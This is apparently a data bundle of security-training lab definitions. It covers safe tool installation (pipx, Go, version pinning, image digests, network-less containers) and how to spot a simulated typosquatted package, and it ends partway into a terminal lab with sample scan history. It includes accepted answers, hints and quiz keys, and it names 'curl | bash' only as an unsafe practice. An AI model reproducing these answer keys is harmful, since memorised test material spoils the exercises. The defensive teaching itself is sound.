`,module:"32-toolkit"},{schema_version:1,id:"05-installing-tools",title:"Installing tools properly",summary:"Give every tool a box of its own with pipx, build one with Go, run one in a container, pin the versions, and leave nothing behind.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["pipx","pip","go","docker","version pinning","typosquatting","PATH"],objectives:["Choose the right way to install a tool","Keep the libraries of tools apart","Pin a version and find out later what was installed","Remove a tool with everything that belongs to it"],standards:{mitre_attack:["T1195.001","T1036.005"],cwe:["CWE-1104","CWE-427"],nist:["SP 800-218"],cis:["Control 2"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/toolbox",apps:["terminal","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Simon Grant",body:"For the next job, everybody uses the same versions of the same tools. My list is in ~/toolbox/please-install.txt. I typed it on the train, so forgive me if something is misspelled.",icon:"report"},docker:{images:["alpine:3.20"]},toolbox:{installed:["pipx tide-scan==0.1.0"]},files:[{path:"/home/learner/toolbox/please-install.txt",age:0,content:`Tools for Northpier
-------------------
pipx     tidescann, version 2.3.1     finds pages on a web server
go       boatyard.example/harbour/keel, version v1.4.2     asks for open ports
docker   alpine:3.20     small box for reading files from the client

Please exactly these versions. Then our results can be compared.
Simon
`},{path:"/home/learner/toolbox/from-client/export.csv",age:0,content:`id,name,berth
1,Nordlys,2
2,Aurora,4
3,Seafarer,1
4,Heron,7
`}]},checks:[{id:"pip",title:"Try the way from old instructions first: `pip install tidescan`. It refuses. What is the name of the error?",type:"answer_submitted",prompt:"Name of the error",accept:["externally-managed-environment","error: externally-managed-environment"],see:{t:"Python: a box for each tool",id:"s-python-a-box-for-each-tool"},near:[{k:"cmd",re:"break-system-packages",fl:"",html:"The option does what its name says. Some programs of Ubuntu need the libraries of the system. The better way comes in the next tasks."},{k:"cmd",re:"^sudo pip",fl:"",html:"As root it would be even worse. Read the message: it recommends pipx."}],hints:["Type exactly <code>pip install tidescan</code> and read the first line.","The name stands after the word <code>error:</code>.","It is <strong>externally-managed-environment</strong>."],learnHtml:"Many instructions on the internet are older than this rule. On a current Ubuntu, <code>pip</code> no longer installs into the Python of the system, because <code>apt</code> manages that one.",answer:{v:"externally-managed-environment"},titleHtml:"Try the way from old instructions first: <code>pip install tidescan</code>. It refuses. What is the name of the error?"},{id:"twin",title:"Read `please-install.txt`. Ask the package index which versions exist of the name that Simon has written, `tidescann`. Which one is there?",type:"answer_submitted",prompt:"Version",accept:["9.9.9"],see:{t:"Names that look alike",id:"s-names-that-look-alike"},near:[{k:"if",cond:"typosquat == tidescann",html:"You have installed it. On a real computer, its code would have run already during the installation. Remove it with <code>pipx uninstall tidescann</code>."},{k:"ans",v:"2.3.1",html:"That is what we want, but it does not exist under this name. Ask the index."},{k:"ans",v:"3.0.0",html:"That is the newest version of the real one, with one n."}],hints:["<code>cat please-install.txt</code>. The name there has one letter too many.","<code>pip index versions NAME</code> asks the package index which versions there are.","<code>pip index versions tidescann</code> shows only one version: <strong>9.9.9</strong>. The real tidescan has 2.3.1."],learnHtml:"Simon has typed the name in a hurry. A package with this name really exists, but look closely before you install it.",answer:{v:"9.9.9"},titleHtml:"Read <code>please-install.txt</code>. Ask the package index which versions exist of the name that Simon has written, <code>tidescann</code>. Which one is there?"},{id:"pipx",title:"That is not our tool. Install the right one, `tidescan`, in version 2.3.1, with `pipx`. Pin the version with `==`",type:"simulated_state",condition:"pipx(tidescan, 2.3.1) && pinnedpipx(tidescan) && nopipx(tidescann)",see:{t:"Python: a box for each tool",id:"s-python-a-box-for-each-tool"},near:[{k:"if",cond:"pipx(tidescann)",html:"You have the wrong one, with two n. Remove it: <code>pipx uninstall tidescann</code>."},{k:"if",cond:"pipx(tidescan, 3.0.0)",html:"That is the newest version, not the one from the list. <code>pipx install --force tidescan==2.3.1</code> replaces it."},{k:"if",cond:"pipx(tidescan, 2.3.1) && !pinnedpipx(tidescan)",html:"The version is right, but pipx should also remember which one you asked for. Name it: <code>pipx install --force tidescan==2.3.1</code>."},{k:"cmd",re:"pipx install tidescan 2",fl:"",html:"The version belongs to the name, without a space: <code>tidescan==2.3.1</code>."}],hints:["The command is <code>pipx install</code>, then the name, then the version.","No space around <code>==</code>, and only one n at the end of the name.","<code>pipx install tidescan==2.3.1</code>"],learnHtml:"<code>pipx</code> makes a folder of its own for each tool, with its own libraries, and puts only the command where your shell finds it. <code>==</code> fixes the version, so that everybody in the team has the same.",answer:{cmds:["pipx install tidescan==2.3.1"]},titleHtml:"That is not our tool. Install the right one, <code>tidescan</code>, in version 2.3.1, with <code>pipx</code>. Pin the version with <code>==</code>"},{id:"path",title:"The shell does not find it yet. Let `pipx` repair the `PATH`, read `.bashrc` again, and ask the tool for its version",type:"simulated_state",condition:"tidescan-version == 2.3.1 && has(/home/learner/.bashrc, /\\.local\\/bin/)",see:{t:"PATH, and where it is kept",id:"s-path-and-where-it-is-kept"},near:[{k:"cmd",re:"^tidescan",fl:"",html:"&quot;command not found&quot;? Then the open terminal does not know the new PATH yet. <code>source ~/.bashrc</code> reads the file again."},{k:"if",cond:"tidescan-version == 2.3.1 && !has(/home/learner/.bashrc, /local\\/bin/)",html:"It works in this terminal, but tomorrow it is forgotten. <code>pipx ensurepath</code> writes it into <code>~/.bashrc</code>."}],hints:["<code>pipx ensurepath</code> writes the line into <code>~/.bashrc</code>.","This terminal has read <code>.bashrc</code> long ago. Read it again with <code>source</code>.","<code>pipx ensurepath</code>, then <code>source ~/.bashrc</code>, then <code>tidescan --version</code>"],learnHtml:"The command lies in <code>~/.local/bin</code>. The shell looks only into the folders of its <code>PATH</code>, and this one is not there yet. <code>pipx</code> has already told you so.",answer:{cmds:["pipx ensurepath","source ~/.bashrc","tidescan --version"]},titleHtml:"The shell does not find it yet. Let <code>pipx</code> repair the <code>PATH</code>, read <code>.bashrc</code> again, and ask the tool for its version"},{id:"libs",title:"Every pipx tool has its own libraries. Which version of `httpkit` lies in the box of `tidescan`?",type:"answer_submitted",prompt:"Version",accept:["1.4.2"],see:{t:"Python: a box for each tool",id:"s-python-a-box-for-each-tool"},near:[{k:"cmd",re:"^pip list",fl:"",html:"That is the list of the system. You want to look into the box: <code>pipx runpip tidescan list</code>."},{k:"ans",v:"2.3.1",html:"That is tidescan itself. Look at the line httpkit."}],hints:["<code>pipx runpip</code> runs <code>pip</code> inside the box of one tool.","<code>pipx runpip tidescan list</code> shows all the libraries there.","<code>httpkit</code> has version <strong>1.4.2</strong>."],learnHtml:"Here you see what the box is good for. These libraries belong to <code>tidescan</code> alone, and no other tool can break them.",answer:{v:"1.4.2"},titleHtml:"Every pipx tool has its own libraries. Which version of <code>httpkit</code> lies in the box of <code>tidescan</code>?"},{id:"up",title:"Version 3.0.0 exists already. Does `==` protect you from it? Run `pipx upgrade tidescan`. Which version do you have after that?",type:"answer_submitted",prompt:"Version",accept:["3.0.0"],see:{t:"Pinning",id:"s-pinning"},near:[{k:"ans",v:"2.3.1",html:"Look at <code>pipx list --short</code>. The upgrade has taken the newest one."}],hints:["Type <code>pipx upgrade tidescan</code> and read the answer.","<code>pipx list --short</code> shows what is there now.","It is <strong>3.0.0</strong> now. pipx 1.5 and newer have <code>pipx pin tidescan</code> for a real lock. Ubuntu 24.04 has pipx 1.4.3, without it."],learnHtml:"<code>==</code> chooses the version on the day of the installation. It is no lock: <code>pipx upgrade</code> and <code>pipx upgrade-all</code> take the newest one. See for yourself.",answer:{v:"3.0.0"},titleHtml:"Version 3.0.0 exists already. Does <code>==</code> protect you from it? Run <code>pipx upgrade tidescan</code>. Which version do you have after that?"},{id:"back",title:"The list of the team says 2.3.1. Bring this version back",type:"simulated_state",after:"up",condition:"pipx(tidescan, 2.3.1) && pinnedpipx(tidescan) && pipx-upgraded || pipx(tidescan, 2.3.1) && pinnedpipx(tidescan) && typed(/--force|uninstall|reinstall/)",see:{t:"Pinning",id:"s-pinning"},near:[{k:"cmd",re:"^pipx install (?!.*--force)",fl:"",html:"It is installed already, so pipx does nothing. Add <code>--force</code>."},{k:"cmd",re:"^pipx upgrade",fl:"",html:"<code>upgrade</code> knows only one direction: the newest. Install the exact version with <code>--force</code>."},{k:"cmd",re:"^pipx reinstall",fl:"",html:"<code>reinstall</code> takes the newest one again, because the upgrade has forgotten the <code>==</code>."}],hints:["<code>pipx install</code> alone says that tidescan is there already, and does nothing.","<code>--force</code> replaces what is there.","<code>pipx install --force tidescan==2.3.1</code>"],learnHtml:"A new main version in the middle of a job can change how a tool counts, and then two results no longer fit together. So back to the version of the list.",answer:{cmds:["pipx install --force tidescan==2.3.1"]},titleHtml:"The list of the team says 2.3.1. Bring this version back"},{id:"go",title:"Now `keel`, a program in Go. Install version `v1.4.2` with `go install`",type:"simulated_state",condition:"gobin(keel, v1.4.2)",see:{t:"Go: one file, and it remembers",id:"s-go-one-file-and-it-remembers"},near:[{k:"cmd",re:"@latest",fl:"",html:"That is the newest one today, and another one next month. The list says <code>v1.4.2</code>."},{k:"cmd",re:"@1\\.4\\.2",fl:"",html:"In Go, versions begin with a v: <code>@v1.4.2</code>."},{k:"cmd",re:"keel\\/v2",fl:"",html:"That is version 2, a different one. Take the path without <code>/v2</code>."}],hints:["The form is <code>go install PATH@VERSION</code>. Path and version are in the list from Simon.","The version begins with a v.","<code>go install boatyard.example/harbour/keel@v1.4.2</code>"],learnHtml:"A Go program is a single file without libraries beside it. <code>go install</code> fetches the source of one version, builds it, and puts the result into <code>~/go/bin</code>.",answer:{cmds:["go install boatyard.example/harbour/keel@v1.4.2"]},titleHtml:"Now <code>keel</code>, a program in Go. Install version <code>v1.4.2</code> with <code>go install</code>"},{id:"mod",title:"A Go program remembers where it came from. Ask `~/go/bin/keel` with `go version -m`. Which **module path** does it show?",type:"answer_submitted",prompt:"Module path",accept:["boatyard.example/harbour/keel","https://boatyard.example/harbour/keel"],see:{t:"Go: one file, and it remembers",id:"s-go-one-file-and-it-remembers"},near:[{k:"ans",v:"v1.4.2",html:"That is the version. The path stands in front of it."}],hints:["<code>go version</code> can also look at a file. With <code>-m</code> it shows the module.","<code>go version -m ~/go/bin/keel</code>, and read the line that begins with <code>mod</code>.","It is <strong>boatyard.example/harbour/keel</strong>."],learnHtml:"Imagine you find this file in two years and nobody remembers it. The program itself can tell you: path, version and checksum are built in.",answer:{v:"boatyard.example/harbour/keel"},titleHtml:"A Go program remembers where it came from. Ask <code>~/go/bin/keel</code> with <code>go version -m</code>. Which <strong>module path</strong> does it show?"},{id:"gopath",title:"Add `~/go/bin` to the `PATH` in `~/.bashrc`, so that it is still there tomorrow. Then run `keel -version` without a path",type:"simulated_state",condition:"has(/home/learner/.bashrc, /^[^#]*PATH\\+?=.*go\\/bin/m) && keel-version ~ /1\\.4\\.2/ && typed(/^keel\\s+--?version/)",see:{t:"PATH, and where it is kept",id:"s-path-and-where-it-is-kept"},near:[{k:"cmd",re:"^export PATH",fl:"",html:"That works until you close this terminal. Write the line into <code>~/.bashrc</code>."},{k:"if",cond:'has(/home/learner/.bashrc, /PATH\\+?=[^\\n]*"[^"\\n]*:~\\//)',html:"Inside quotation marks, <code>~</code> is not replaced. Write <code>$HOME/go/bin</code>."},{k:"if",cond:"!has(/home/learner/.bashrc, /HISTSIZE/)",html:"The old content of <code>.bashrc</code> is gone. <code>&gt;</code> replaces a file, <code>&gt;&gt;</code> adds to it. Use the reset button of the lab."},{k:"if",cond:"keel-version ~ /1\\.4\\.2/ && !typed(/^keel\\s+--?version/)",html:"It answers when you write the whole path. Now without a path."}],hints:["The line for <code>~/.bashrc</code> begins with <code>export PATH=</code>, then the old value <code>$PATH</code>, then a colon and the new folder.","<code>echo &#39;export PATH=&quot;$PATH:$HOME/go/bin&quot;&#39; &gt;&gt; ~/.bashrc</code>, with <strong>two</strong> arrows, so that the rest of the file stays.","Then <code>source ~/.bashrc</code> and <code>keel -version</code>"],learnHtml:"The same story as before, but this time you write the line yourself. Your own folders go to the end of the <code>PATH</code>, so that nothing in them can replace a program of the system.",answer:{cmds:[`echo 'export PATH="$PATH:$HOME/go/bin"' >> ~/.bashrc`,"source ~/.bashrc","keel -version"]},titleHtml:"Add <code>~/go/bin</code> to the <code>PATH</code> in <code>~/.bashrc</code>, so that it is still there tomorrow. Then run <code>keel -version</code> without a path"},{id:"digest",title:"A tag like `alpine:3.20` can point to something else tomorrow, a digest cannot. Write the image with its digest into `images.lock`, in the form `alpine@sha256:...`",type:"simulated_state",condition:"has(/home/learner/toolbox/images.lock, /alpine@sha256:d13907e0b9c6e7807b8401cea45636d24a03c717b6cd4d9b4791083e2ba61ba8/)",see:{t:"Pinning",id:"s-pinning"},near:[{k:"if",cond:"has(/home/learner/toolbox/images.lock, /alpine:3\\.20/)",html:"That is the tag. The form with a digest is <code>alpine@sha256:...</code>."},{k:"if",cond:"exists(/home/learner/toolbox/images.lock) && !has(/home/learner/toolbox/images.lock, /sha256:[0-9a-f]{64}/)",html:"A digest has 64 characters after <code>sha256:</code>. The IMAGE ID is only the beginning."}],hints:["<code>docker images</code> has an option that shows the digests.","Copy the text after <code>sha256:</code> completely. The line has the form <code>alpine@sha256:...</code>.","<code>echo &quot;alpine@$(docker images --digests | awk &#39;/^alpine/{print $3}&#39;)&quot; &gt; images.lock</code>"],learnHtml:"The owner of an image can stick the label <code>3.20</code> onto something else at any time. The <strong>digest</strong> is a hash of the content, so it cannot change without becoming another one.",answer:{cmds:[`echo "alpine@$(docker images --digests | awk '/^alpine/{print $3}')" > images.lock`]},titleHtml:"A tag like <code>alpine:3.20</code> can point to something else tomorrow, a digest cannot. Write the image with its digest into <code>images.lock</code>, in the form <code>alpine@sha256:...</code>"},{id:"box",title:"Read the file of the client in a throw-away container: without a network, with the folder `from-client` mounted read-only. Count the lines of `export.csv` with `wc -l`",type:"simulated_state",condition:"typed(/docker run (?=.*--rm)(?=.*--net(work)?[= ]none)(?=.*(:ro\\b|readonly)).*wc -l/)",see:{t:"Try without traces",id:"s-try-without-traces"},near:[{k:"cmd",re:"docker run (?!.*--net)",fl:"",html:"It can still reach the internet. Add <code>--network none</code>."},{k:"cmd",re:"docker run (?!.*(:ro|readonly))",fl:"",html:"It could change the file of the client. Write <code>:ro</code> after the path inside the box."},{k:"cmd",re:"docker run (?!.*--rm)",fl:"",html:"The stopped container stays on your disk. Add <code>--rm</code>."}],hints:["You need three things after <code>docker run</code>: <code>--rm</code>, <code>--network none</code>, and <code>-v FOLDER:/work:ro</code>.","Then the image, and the command with the path <strong>inside</strong> the box: <code>wc -l /work/export.csv</code>.","<code>docker run --rm --network none -v ~/toolbox/from-client:/work:ro alpine:3.20 wc -l /work/export.csv</code>"],learnHtml:"The client has sent a file. You only want to count its lines, so it gets a box without a way out: no network, no right to write, and gone afterwards.",answer:{cmds:["docker run --rm --network none -v ~/toolbox/from-client:/work:ro alpine:3.20 wc -l /work/export.csv"]},titleHtml:"Read the file of the client in a throw-away container: without a network, with the folder <code>from-client</code> mounted read-only. Count the lines of <code>export.csv</code> with <code>wc -l</code>"},{id:"gone",title:"`pipx list` still shows a tool that somebody has installed by mistake. It prints tide tables. Remove it",type:"simulated_state",condition:"nopipx(tide-scan) && pipx(tidescan)",see:{t:"Python: a box for each tool",id:"s-python-a-box-for-each-tool"},near:[{k:"if",cond:"nopipx(tidescan)",html:"You have removed <code>tidescan</code>, the one that we need. Install it again: <code>pipx install tidescan==2.3.1</code>."}],hints:["<code>pipx list</code> shows both. Compare the names.","The command is <code>pipx uninstall</code>.","<code>pipx uninstall tide-scan</code>"],learnHtml:"Somebody wanted <code>tidescan</code> and got <code>tide-scan</code>. It is harmless and useless. Because it lives in a box, nothing is left of it afterwards.",answer:{cmds:["pipx uninstall tide-scan"]},titleHtml:"<code>pipx list</code> still shows a tool that somebody has installed by mistake. It prints tide tables. Remove it"},{id:"lock",title:"Save the short list of all pipx tools with their versions as `pipx.txt`",type:"simulated_state",condition:"has(/home/learner/toolbox/pipx.txt, /^tidescan 2\\.3\\.1$/m) && !has(/home/learner/toolbox/pipx.txt, /tide-scan/)",see:{t:"The list",id:"s-the-list"},near:[{k:"if",cond:"has(/home/learner/toolbox/pipx.txt, /venvs are in/)",html:"That is the long form. A script reads the short one more easily: <code>--short</code>."}],hints:["<code>pipx list</code> has a short form, one line for each tool.","Send the output into the file with <code>&gt;</code>.","<code>pipx list --short &gt; pipx.txt</code>"],learnHtml:"With this file, a colleague can have the same tools in a minute, and so can you, after your laptop is gone. That will happen in lab 16.",answer:{cmds:["pipx list --short > pipx.txt"]},titleHtml:"Save the short list of all pipx tools with their versions as <code>pipx.txt</code>"}],flags:[],quiz:[{id:"q1",prompt:"What does `pipx` do that `pip` does not?",options:["It can also install programs in Go","It checks the source code for malware","It gives every program its own box with its own libraries","It downloads faster, because it asks several servers at once"],correct:2,explanation:"Two tools often need two versions of the same library. In one common place, the second one breaks the first. In separate boxes, both work.",promptHtml:"What does <code>pipx</code> do that <code>pip</code> does not?",optionsHtml:["It can also install programs in Go","It checks the source code for malware","It gives every program its own box with its own libraries","It downloads faster, because it asks several servers at once"],explHtml:"Two tools often need two versions of the same library. In one common place, the second one breaks the first. In separate boxes, both work."},{id:"q2",prompt:"`pip` says `externally-managed-environment`. What is the right answer to it?",options:["Use `pipx`, a virtual environment, or the package from apt","Add `--break-system-packages`, because the message itself names this way","Remove the Python of the system","Install it as root with `sudo pip`"],correct:0,explanation:"The Python of the system belongs to apt, and parts of Ubuntu need it. The option has its name for a reason.",promptHtml:"<code>pip</code> says <code>externally-managed-environment</code>. What is the right answer to it?",optionsHtml:["Use <code>pipx</code>, a virtual environment, or the package from apt","Add <code>--break-system-packages</code>, because the message itself names this way","Remove the Python of the system","Install it as root with <code>sudo pip</code>"],explHtml:"The Python of the system belongs to apt, and parts of Ubuntu need it. The option has its name for a reason."},{id:"q3",prompt:"A package `tidescann` with one version, 9.9.9, uploaded on Saturday by an unknown person. What is that most likely?",options:["A translation of the tool","A trap for people who mistype the name","The newest version of tidescan, with a small mistake in the name"],correct:1,explanation:"The trick is called typosquatting. A very high version number shall also win against the real one wherever only numbers are compared.",promptHtml:"A package <code>tidescann</code> with one version, 9.9.9, uploaded on Saturday by an unknown person. What is that most likely?",optionsHtml:["A translation of the tool","A trap for people who mistype the name","The newest version of tidescan, with a small mistake in the name"],explHtml:"The trick is called typosquatting. A very high version number shall also win against the real one wherever only numbers are compared."},{id:"q4",prompt:"Why do testers pin versions?",options:["Old versions are always safer, because all their holes are known already","Results can be repeated, and no update comes in the middle of a job","The package index allows only one download"],correct:1,explanation:"Pinning is no excuse for never updating. You choose the moment: between two jobs, for all of the team, and written down.",promptHtml:"Why do testers pin versions?",optionsHtml:["Old versions are always safer, because all their holes are known already","Results can be repeated, and no update comes in the middle of a job","The package index allows only one download"],explHtml:"Pinning is no excuse for never updating. You choose the moment: between two jobs, for all of the team, and written down."},{id:"q5",prompt:'`docker run --rm --network none -v "$PWD":/work:ro ...` What can a bad file in this folder do?',options:["Not much: it cannot write into the folder and cannot send anything out","Encrypt the folder, and send it to somebody","Nothing at all, since a container is as good as a separate computer"],correct:0,explanation:"No network, no right to write, and the container is gone afterwards. Containers share the kernel with your computer, though, so for real malware you use a virtual machine. See lab 12.",promptHtml:"<code>docker run --rm --network none -v &quot;$PWD&quot;:/work:ro ...</code> What can a bad file in this folder do?",optionsHtml:["Not much: it cannot write into the folder and cannot send anything out","Encrypt the folder, and send it to somebody","Nothing at all, since a container is as good as a separate computer"],explHtml:"No network, no right to write, and the container is gone afterwards. Containers share the kernel with your computer, though, so for real malware you use a virtual machine. See lab 12."}],groups:[{title:"Python tools",checks:["pip","twin","pipx","path","libs","up","back"]},{title:"Go",checks:["go","mod","gopath"]},{title:"Containers",checks:["digest","box"]},{title:"Tidy up",checks:["gone","lock"]}],walk:`<ol>
<li><code>pip install tidescan</code>, and read the first line.</li>
<li><code>pip index versions tidescann</code>.</li>
<li><code>pipx install tidescan==2.3.1</code>.</li>
<li><code>pipx ensurepath</code>, <code>source ~/.bashrc</code>, <code>tidescan --version</code>.</li>
<li><code>pipx runpip tidescan list</code>.</li>
<li><code>pipx upgrade tidescan</code> jumps to 3.0.0.</li>
<li><code>pipx install --force tidescan==2.3.1</code> brings it back.</li>
<li><code>go install ...@v1.4.2</code>.</li>
<li><code>go version -m ~/go/bin/keel</code>.</li>
<li>Extend the <code>PATH</code> in <code>~/.bashrc</code>.</li>
<li><code>docker images --digests</code>, and write the digest into <code>images.lock</code>.</li>
<li><code>docker run</code> without a network and with <code>:ro</code>.</li>
<li><code>pipx uninstall tide-scan</code>.</li>
<li><code>pipx list --short &gt; pipx.txt</code>.</li>
</ol>
`,lessonHtml:`<p>After a year of <code>pip install</code> and &quot;just run this script&quot;, nobody can say any more what is on a computer. Tools disturb each other, an update breaks three of them, and nothing can be removed. It does not take more time to do it right. It only takes four habits: a box for each tool, a fixed version, a list, and a clean way out.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which way to install fits which kind of tool</li>
<li>How <code>pipx</code> keeps Python tools apart</li>
<li>How to install and identify a program in Go</li>
<li>What pinning is, with versions and with digests</li>
<li>How to try a tool without leaving traces</li>
</ul>
<h2 id="s-which-way">Which way?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Source</th>
<th>Good for</th>
<th>Weak point</th>
</tr>
</thead>
<tbody><tr>
<td><code>apt</code></td>
<td>everything that is there: signed, updated, easy to remove</td>
<td>often an older version</td>
</tr>
<tr>
<td><code>pipx</code></td>
<td>programs written in Python</td>
<td>names can be mistyped, everybody may upload</td>
</tr>
<tr>
<td><code>go install</code></td>
<td>programs written in Go</td>
<td>builds from the source, no updates by itself</td>
</tr>
<tr>
<td>Container</td>
<td>tools with many parts, one-time use, files that you do not trust</td>
<td>shares the kernel with your computer</td>
</tr>
<tr>
<td>Release file (<code>.deb</code>, <code>.tar.gz</code>)</td>
<td>when there is nothing else</td>
<td>you check and update by hand, see lab 4</td>
</tr>
<tr>
<td><code>curl ... | bash</code></td>
<td>nothing</td>
<td>see lab 4</td>
</tr>
</tbody></table></div>
<p>Take the first row that has what you need.</p>
<h2 id="s-python-a-box-for-each-tool">Python: a box for each tool</h2>
<p>A Python program needs <strong>libraries</strong>. If all of them go into one common place, tool A wants version 1 of a library, tool B wants version 2, and one of them loses. On Debian and Ubuntu, parts of the system itself are written in Python. That is why <code>pip</code> refuses today:</p>
<pre><code>error: externally-managed-environment
</code></pre>
<p>The option <code>--break-system-packages</code> exists, and its name tells you what it does. Use <code>pipx</code> instead. It makes a <strong>virtual environment</strong>, a folder with its own libraries, for each tool, and puts only the command into <code>~/.local/bin</code>:</p>
<pre><code class="language-bash">pipx install tidescan==2.3.1     # exactly this version
pipx ensurepath                  # once: put ~/.local/bin into the PATH
pipx list                        # what is there
pipx runpip tidescan list        # the libraries in the box of this tool
pipx uninstall tidescan          # the tool, its box and its command are gone
pipx run logmoor --help          # use it once, without installing it
</code></pre>
<p><code>ensurepath</code> writes a line into <code>~/.bashrc</code>. An open terminal does not notice. Open a new one, or read the file again with <code>source ~/.bashrc</code>.</p>
<p><code>tidescan</code>, <code>keel</code> and <code>logmoor</code> are invented programs of these labs. <code>pipx</code>, <code>pip</code> and <code>go</code> behave like the real ones.</p>
<h2 id="s-names-that-look-alike">Names that look alike</h2>
<p>Everybody can upload a package to the Python index. So people upload packages whose names look like well-known ones: a doubled letter, a dash, a changed order. This is <strong>typosquatting</strong>. It lives from people who type quickly, and it works, because an installation already runs code of the package. Signs of a trap:</p>
<ul>
<li>only one version, and a strange one like <code>9.9.9</code></li>
<li>uploaded a few days ago, no home page, no licence</li>
<li>the name is nearly the one that you know</li>
</ul>
<p><code>pip index versions NAME</code> shows which versions exist. Copy the name from the website of the project, not from memory.</p>
<h2 id="s-go-one-file-and-it-remembers">Go: one file, and it remembers</h2>
<p><code>go install</code> fetches the source, builds it, and puts one file into <code>~/go/bin</code>:</p>
<pre><code class="language-bash">go install boatyard.example/harbour/keel@v1.4.2
go version -m ~/go/bin/keel
</code></pre>
<p>The path tells where the source is, and after the <code>@</code> stands the version. <code>@latest</code> takes the newest one: comfortable, and next month you do not know what you had. Go compares the checksum of what it downloads with a public list (<code>sum.golang.org</code>), so a version cannot be exchanged unnoticed.</p>
<p><code>go version -m</code> reads the build information <strong>out of the finished program</strong>: path, version, checksum. That helps when you find a program and nobody knows where it came from.</p>
<p><code>~/go/bin</code> must be in the <code>PATH</code>, too. The downloaded sources stay in <code>~/go/pkg/mod</code>, and <code>go clean -modcache</code> removes them.</p>
<h2 id="s-path-and-where-it-is-kept">PATH, and where it is kept</h2>
<pre><code class="language-bash">echo &#39;export PATH=&quot;$PATH:$HOME/go/bin&quot;&#39; &gt;&gt; ~/.bashrc
source ~/.bashrc
</code></pre>
<p>Put your own folders at the <strong>end</strong>. If they stood in front, a file called <code>ls</code> in <code>~/go/bin</code> would be used instead of the real one. For the same reason, never put <code>.</code> (the current folder) into the <code>PATH</code>.</p>
<h2 id="s-pinning">Pinning</h2>
<p><strong>Pinning</strong> means to fix a version. For a tester that has three reasons: results of the team can be compared, the report can say with what you tested, and no update surprises you in the middle of a job. Updates come between the jobs, for everybody, on purpose.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Loose</th>
<th>Pinned</th>
</tr>
</thead>
<tbody><tr>
<td>pipx</td>
<td><code>tidescan</code></td>
<td><code>tidescan==2.3.1</code></td>
</tr>
<tr>
<td>Go</td>
<td><code>keel@latest</code></td>
<td><code>keel@v1.4.2</code></td>
</tr>
<tr>
<td>apt</td>
<td><code>restic</code></td>
<td><code>restic=0.16.4-2ubuntu0.1</code>, then <code>apt-mark hold</code></td>
</tr>
<tr>
<td>Container</td>
<td><code>alpine:3.20</code></td>
<td><code>alpine@sha256:d139...</code></td>
</tr>
</tbody></table></div>
<p>With pipx, <code>==</code> fixes the version only when you install. <code>pipx upgrade</code> jumps to the newest one. So during a job you do not run <code>pipx upgrade</code>, and after a mistake <code>pipx install --force tidescan==2.3.1</code> brings the version of the list back. pipx 1.5 and newer can lock a tool with <code>pipx pin NAME</code>.</p>
<p>A <strong>tag</strong> of a container image is only a label, and its owner can stick it onto another image tomorrow. A <strong>digest</strong> is the hash of the content. The same digest is always the same image: <code>docker images --digests</code> shows it.</p>
<h2 id="s-try-without-traces">Try without traces</h2>
<pre><code class="language-bash">docker run --rm --network none -v &quot;$PWD/from-client:/work:ro&quot; alpine:3.20 wc -l /work/export.csv
</code></pre>
<p><code>--rm</code> removes the container afterwards. <code>--network none</code> takes away every way out. <code>:ro</code> mounts the folder <strong>read-only</strong>. That is a good way to look at files that you have not made yourself. It is not strong enough for malware: a container uses the kernel of your computer, so for that you take a virtual machine.</p>
<h2 id="s-the-list">The list</h2>
<p>A toolkit that cannot be rebuilt is a coincidence. Keep the lists in the folder that you put into Git:</p>
<pre><code class="language-bash">pipx list --short &gt; pipx.txt
</code></pre>
<p>In lab 14 a script reads such lists and builds a complete new computer.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://pipx.pypa.io/stable/" target="_blank" rel="noopener noreferrer">pipx, documentation</a></li>
<li><a href="https://peps.python.org/pep-0668/" target="_blank" rel="noopener noreferrer">PEP 668, Marking Python base environments as &quot;externally managed&quot;</a></li>
<li><a href="https://go.dev/ref/mod#go-install" target="_blank" rel="noopener noreferrer">Go Modules Reference: go install</a></li>
<li><a href="https://docs.docker.com/build/building/best-practices/#pin-base-image-versions" target="_blank" rel="noopener noreferrer">Docker: pin base image versions</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"06-terminal",title:"The terminal as a workplace",summary:"Split the terminal, leave a job running and come back to it, put times into your history, and record a session so that you can prove what you did.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["tmux","bash history","script","logging","productivity"],objectives:["Work in several panes and windows","Leave a session and come back without losing anything","Keep a history with date and time","Record a whole session and play it again"],standards:{nist:["SP 800-115","SP 800-92"],cwe:["CWE-214"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/northpier",apps:["terminal","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter",body:"Yesterday Simon closed his laptop, and a scan of four hours was gone. Please learn tmux before the same happens to you. And keep a log. The client will ask what we did at 14:10.",icon:"terminal"},toolbox:{system:{keel:"1.4.2"},range:{home:"203.0.113.87",targets:[{host:"stage.northpier.example",ip:"198.51.100.80",name:"Northpier Ferries, test system",ports:{"22":"ssh","443":"https"}},{host:"shop.northpier.example",ip:"198.51.100.81",name:"Northpier Ferries, test shop",ports:{"443":"https"}}]}},files:[{path:"/home/learner/northpier/probe.sh",mode:"755",age:0,content:`#!/bin/bash
# A slow job: stands for a scan that takes hours
rm -f probe-done.txt
for i in $(seq 1 12); do
  echo "[$i/12] asking part $i of the list ..."
  sleep 0.4
done
echo "finished, 3 of 12 parts have answered"
echo "finished" > probe-done.txt
`},{path:"/home/learner/northpier/logs",dir:!0},{path:"/home/learner/northpier/simon_history",age:0,content:`#1794921002
cd northpier
#1794921031
guard 198.51.100.80 && keel -host 198.51.100.80 -ports 22,80,443
#1794924598
guard 198.51.100.81 && keel -host 198.51.100.81 -ports 22,80,443
#1794927310
nano notes.md
#1794928200
ssh stage.northpier.example
